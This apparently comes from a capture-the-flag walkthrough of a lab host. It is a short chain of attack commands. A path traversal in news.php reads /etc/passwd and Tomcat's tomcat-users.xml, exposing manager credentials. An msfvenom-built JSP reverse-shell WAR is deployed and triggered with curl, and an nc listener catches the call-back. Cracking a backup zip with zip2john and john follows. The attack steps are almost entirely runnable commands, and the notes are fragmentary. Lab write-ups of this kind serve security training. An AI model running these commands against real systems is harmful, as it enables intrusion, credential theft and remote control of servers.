f22,80,8080

 **`view-source:http://10.10.10.194/news.php?file=../../../../../etc/passwd`**
### Getting Tomcat Credential File

`**view-source:http://10.10.10.194/news.php**`**`?file=../../../../../../usr/share/tomcat9/etc/tomcat-users.xml`**.

So the username and password for tomcat host-manager is **`tomcat : $3cureP4s5w0rd123!`**
### **Create Reverse Shell**

**`$ msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.197 LPORT=1234 -f war > shell.war`**

### **Upload Reverse Shell**

**`$ curl -u 'tomcat':'$3cureP4s5w0rd123!' -T shell.war 'http://10.10.10.194:8080/manager/text/deploy?path=/my-shell'`**

### **List Deployed Shell**

**`$ curl -u 'tomcat':'$3cureP4s5w0rd123!' http://10.10.10.194:8080/manager/text/list`**

### **Start Netcat Listener**

**`$ nc -nvlp 1234`**

### **Execute the deployed shell**

**`$ curl -u 'tomcat':'$3cureP4s5w0rd123!' http://10.10.10.194:8080/my-shell/`**

zip2john 16162020_backup.zip > zip.hash
john zip.hash --wordlist=/usr/share/wordlists/rockyou.txt


python3 -c 'import pty; pty.spawn("/bin/bash")'
